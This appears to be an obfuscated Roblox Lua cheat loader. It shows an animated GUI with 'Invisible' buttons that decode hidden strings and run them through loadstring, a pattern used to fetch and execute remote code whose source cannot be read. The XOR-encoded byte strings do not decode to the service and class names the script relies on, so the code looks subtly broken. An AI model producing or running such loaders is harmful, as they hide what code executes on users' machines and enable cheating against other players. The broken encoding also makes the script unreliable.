
local _v = tostring
local _Gx = string.char
local function _E(s) 
    local o = ""
    for i = 1, #s do
        o = o .. _Gx(s:byte(i) ~ 0x6A)
    end
    return o
end

local function _D(code)
    return loadstring(code)()
end

-- Cadenas encriptadas
local encGui = _E("\171\198\198\192\197\207\129\208\197\207\203\207\129")
local encInv1 = _E("\219\136\140\130\135\141\198\195\192\140\130\135\134\130\219\131\135\130\128\132\143\129\143\128\130\138\221\132")
local encInv2 = _E("\216\135\130\143\196\195\192\144\128\132\135\134\199\197\221\135\132\143\140\141\215\138\131\196\193")

local encLoad1 = _E("\193\142\142\156\156\135\136\128\164\158\150\148\158\158\129\164\130\152\154\133\155\165\134\154\139\134\152\164")
local encLoad2 = _E("\193\142\142\156\156\135\136\128\164\158\150\148\158\158\129\164\130\152\154\133\155\165\143\143\152\148\164")

local Players = game:GetService(_E("\197\205\199\204\194\205"))
local TweenService = game:GetService(_E("\199\194\197\205\199\197\202\194\197"))
local player = Players.LocalPlayer
local playerGui = player:WaitForChild(_E("\207\199\192\205\197\207\203\207"))

local sg = Instance.new(_E("\195\200\205\205\199\198\207"))
sg.Name = encGui
sg.ResetOnSpawn = false
sg.Parent = playerGui

local function _anim(o)
    coroutine.wrap(function()
        local p, up = 0, true
        while o and o.Parent do
            local v = p * 255
            local c = Color3.fromRGB(v, 0, 0)
            o.TextColor3 = c
            if o:IsA(_E("\195\200\205\197\202\203\195")) then 
                o.BorderColor3 = c 
            end
            if up then 
                p = p + 0.03 + p*0.02
                if p >= 1 then p, up = 1, false end
            else
                p = p - 0.03 - (1-p)*0.02
                if p <= 0 then p, up = 0, true end
            end 
            task.wait(0.05)
        end
    end)()
end

local title = Instance.new(_E("\195\200\205\197\202\203\200"))
title.Size = UDim2.new(1,0,0,40)
title.Position = UDim2.new(0,0,0.1,0)
title.BackgroundTransparency = 1
title.Text = _E("\169\198\194\207\205\193\195\133\129\207\193")
title.Font = Enum.Font.SourceSansBold
title.TextSize = 28
title.TextColor3 = Color3.fromRGB(255,0,0)
title.Parent = sg
_anim(title)

local function _btn(txt, pos, exe)
    local b = Instance.new(_E("\195\200\205\197\202\203\195"))
    b.Size = UDim2.new(0,140,0,60)
    b.Position = pos
    b.BackgroundTransparency = 0.7
    b.BackgroundColor3 = Color3.fromRGB(80,80,80)
    b.BorderSizePixel = 3
    b.BorderColor3 = Color3.fromRGB(255,0,0)
    b.Text = txt
    b.Font = Enum.Font.SourceSansBold
    b.TextSize = 22
    b.TextColor3 = Color3.fromRGB(255,0,0)
    b.Parent = sg

    _anim(b)

    b.MouseButton1Click:Connect(function()
        local T = TweenInfo.new(0.5, Enum.EasingStyle.Quad, Enum.EasingDirection.InOut)

        TweenService:Create(title, T, {TextTransparency = 1}):Play()
        TweenService:Create(title, T, {Size = UDim2.new(1,0,0,0)}):Play()

        for _, c in ipairs(sg:GetChildren()) do
            if c:IsA(_E("\195\200\205\197\202\203\195")) then
                TweenService:Create(c, T, {TextTransparency = 1, BackgroundTransparency = 1}):Play()
                TweenService:Create(c, T, {Size = UDim2.new(0,0,0,0)}):Play()
            end
        end

        task.wait(0.5)
        sg:Destroy()

        if exe then exe() end
    end)
end

_btn("Invisible", UDim2.new(0.2,0,0.4,0), function()
    _D(_E(encLoad1))(_E(encInv1))
end)

_btn("Invisible v2", UDim2.new(0.6,0,0.4,0), function()
    _D(_E(encLoad2))(_E(encInv2))
end)
